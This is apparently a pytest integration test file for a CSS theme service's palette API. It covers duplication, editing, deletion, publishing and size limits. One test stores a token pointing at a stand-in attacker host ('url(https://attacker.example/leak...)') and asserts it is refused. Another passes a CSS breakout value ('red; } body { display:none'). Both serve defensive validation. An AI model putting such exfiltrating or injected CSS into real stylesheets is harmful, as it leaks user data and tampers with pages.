"""Eigen paletten maken, dupliceren, bewerken en verwijderen (D8)."""

import json
import uuid

import pytest
from sqlalchemy import text
from sqlalchemy.ext.asyncio import AsyncEngine

from cssthema.services import palette_service
from tests.integration.api_helpers import Api


def name() -> str:
    return f"Test palet {uuid.uuid4().hex[:8]}"


async def builtin(api: Api) -> dict[str, object]:
    palettes = (await api.client.get("/api/v1/palettes")).json()
    return next(p for p in palettes if p["is_builtin"])


async def test_duplicate_edit_and_delete(api: Api) -> None:
    source = await builtin(api)
    response = await api.client.post(
        "/api/v1/palettes", json={"name": name(), "from_palette_id": source["id"]}
    )
    assert response.status_code == 201, response.text
    copy = response.json()
    assert copy["is_builtin"] is False and copy["tokens"] == source["tokens"]
    assert copy["slug"].startswith("test-palet-")

    tokens = {**copy["tokens"], "bg": "#101010", "extra-accent": "rgb(1, 2, 3)"}
    changed = await api.client.patch(
        f"/api/v1/palettes/{copy['id']}", json={"name": "Mijn donker", "tokens": tokens}
    )
    assert changed.status_code == 200, changed.text
    assert changed.json()["name"] == "Mijn donker"
    assert changed.json()["tokens"]["bg"] == "#101010"
    assert list(changed.json()["tokens"])[-1] == "extra-accent"  # eigen tokens achteraan

    # In gebruik: niet verwijderen.
    theme = await api.create_theme(palette_id=copy["id"])
    refused = await api.client.delete(f"/api/v1/palettes/{copy['id']}")
    assert refused.status_code == 409 and refused.json()["code"] == "state_conflict"
    unlinked = await api.client.patch(
        f"/api/v1/themes/{theme['id']}",
        json={"palette_id": None},
        headers={"If-Match": f'"lv-{theme["lock_version"]}"'},
    )
    assert unlinked.status_code == 200, unlinked.text
    assert (await api.client.delete(f"/api/v1/palettes/{copy['id']}")).status_code == 204
    assert (await api.client.get(f"/api/v1/palettes/{copy['id']}")).status_code == 404


async def test_builtin_stays_fixed_and_tokens_are_checked(api: Api) -> None:
    source = await builtin(api)
    edit = await api.client.patch(f"/api/v1/palettes/{source['id']}", json={"name": "Anders"})
    assert edit.status_code == 409
    assert (await api.client.delete(f"/api/v1/palettes/{source['id']}")).status_code == 409

    for bad in ({"bg": "red; } body { display:none"}, {"Bad Name": "red"}, {"bg": " "}):
        response = await api.client.post("/api/v1/palettes", json={"name": name(), "tokens": bad})
        assert response.status_code == 422, (bad, response.text)

    first = (
        await api.client.post("/api/v1/palettes", json={"name": "Dubbel", "tokens": {}})
    ).json()
    second = (
        await api.client.post("/api/v1/palettes", json={"name": "Dubbel", "tokens": {}})
    ).json()
    assert first["slug"] != second["slug"]
    taken = await api.client.post(
        "/api/v1/palettes", json={"name": "x", "slug": first["slug"], "tokens": {}}
    )
    assert taken.status_code == 409
    for palette in (first, second):
        await api.client.delete(f"/api/v1/palettes/{palette['id']}")


async def test_palette_tokens_may_not_load_external_urls(api: Api, engine: AsyncEngine) -> None:
    """Paletwaarden komen pas na de lint in de CSS; ze krijgen dezelfde URL-regels."""
    leak = {"bg": "#000", "leak": "url(https://attacker.example/leak?k=a)"}
    refused = await api.client.post("/api/v1/palettes", json={"name": name(), "tokens": leak})
    assert refused.status_code == 422, refused.text
    assert "attacker.example" in refused.json()["detail"]

    created = await api.client.post(
        "/api/v1/palettes", json={"name": name(), "tokens": {"bg": "#000"}}
    )
    palette = created.json()
    patched = await api.client.patch(f"/api/v1/palettes/{palette['id']}", json={"tokens": leak})
    assert patched.status_code == 422

    # Een palet dat al zo in de database staat (van vóór deze controle): publiceren weigert.
    theme = await api.create_theme(palette_id=palette["id"])
    await api.save_draft(theme, "input{background:var(--ct-leak)}")
    async with engine.begin() as conn:
        await conn.execute(
            text("UPDATE palettes SET tokens = CAST(:t AS jsonb) WHERE id = :id"),
            {"t": json.dumps(leak), "id": palette["id"]},
        )
    published = await api.client.post(
        f"/api/v1/themes/{theme['id']}/publish",
        json={"expected_lock_version": theme["lock_version"]},
    )
    assert published.status_code == 422, published.text
    assert published.json()["code"] == "theme_lint_failed"
    assert "attacker.example" in published.json()["detail"]
    # De gedeelde themaset (zonder publicatie) laat zo'n palet weg.
    themaset = (await api.client.get("/api/v1/themaset")).json()
    assert palette["slug"] not in [t["slug"] for t in themaset["themes"]]
    ct = await api.client.get("/ct/ct-themas.css")
    assert "attacker.example" not in ct.text


async def test_theme_set_shows_the_published_version_only(api: Api) -> None:
    url = "/api/v1/palettes"
    made = (await api.client.post(url, json={"name": name(), "tokens": {"bg": "#010203"}})).json()
    sheet = f"/ct/themas/{made['slug']}.css"
    assert (made["published"], made["publish_pending"]) == (False, True)
    assert (await api.client.get(sheet)).status_code == 404

    published = (await api.client.post(f"{url}/{made['id']}/publish")).json()
    assert (published["published"], published["publish_pending"]) == (True, False)
    assert "#010203" in (await api.client.get(sheet)).text

    edited = await api.client.patch(f"{url}/{made['id']}", json={"tokens": {"bg": "#040506"}})
    assert edited.json()["publish_pending"] is True
    assert "#040506" not in (await api.client.get(sheet)).text
    assert (await api.client.post(f"{url}/{made['id']}/publish")).status_code == 200
    assert "#040506" in (await api.client.get(sheet)).text

    assert (await api.client.delete(f"{url}/{made['id']}")).status_code == 204
    assert (await api.client.get(sheet)).status_code == 404


async def test_total_size_is_limited(api: Api, monkeypatch: pytest.MonkeyPatch) -> None:
    url = "/api/v1/palettes"
    big = {f"t-{n}": "red " * 490 for n in range(20)}
    refused = await api.client.post(url, json={"name": name(), "tokens": big})
    assert refused.status_code == 422 and "32 KB" in refused.json()["detail"]

    small = {"bg": "#010203"}
    made = (await api.client.post(url, json={"name": name(), "tokens": small})).json()
    monkeypatch.setattr(palette_service, "MAX_PUBLISHED_BYTES", 1024)
    full = await api.client.post(f"{url}/{made['id']}/publish")
    assert full.status_code == 422 and full.json()["title"] == "Themaset te groot"
    await api.client.delete(f"{url}/{made['id']}")


async def test_changed_palette_makes_the_theme_publishable(api: Api) -> None:
    """A theme counts as changed once its palette's tokens differ from the live version."""
    source = await builtin(api)
    palette = (
        await api.client.post(
            "/api/v1/palettes", json={"name": name(), "from_palette_id": source["id"]}
        )
    ).json()
    theme = await api.published_theme(css="body { color: var(--ct-bg); }", palette_id=palette["id"])
    detail = (await api.client.get(f"/api/v1/themes/{theme['id']}")).json()
    assert detail["draft_dirty"] is False

    tokens = {**palette["tokens"], "bg": "#123456"}
    edited = await api.client.patch(f"/api/v1/palettes/{palette['id']}", json={"tokens": tokens})
    assert edited.status_code == 200, edited.text

    detail = (await api.client.get(f"/api/v1/themes/{theme['id']}")).json()
    assert detail["draft_dirty"] is True
    version = await api.publish(theme)
    assert version["version_number"] == 2
    css = (await api.client.get(f"/themes/{theme['slug']}@2.css")).text
    assert "#123456" in css
    detail = (await api.client.get(f"/api/v1/themes/{theme['id']}")).json()
    assert detail["draft_dirty"] is False


async def test_palette_without_tokens_does_not_keep_the_theme_changed(api: Api) -> None:
    """An empty palette is stored as an empty snapshot: the theme is clean after publishing."""
    created = await api.client.post("/api/v1/palettes", json={"name": name(), "tokens": {}})
    assert created.status_code == 201, created.text
    palette = created.json()
    theme = await api.published_theme(css="body { color: red; }", palette_id=palette["id"])
    detail = (await api.client.get(f"/api/v1/themes/{theme['id']}")).json()
    assert detail["draft_dirty"] is False

    edited = await api.client.patch(
        f"/api/v1/palettes/{palette['id']}", json={"tokens": {"bg": "#123456"}}
    )
    assert edited.status_code == 200, edited.text
    detail = (await api.client.get(f"/api/v1/themes/{theme['id']}")).json()
    assert detail["draft_dirty"] is True
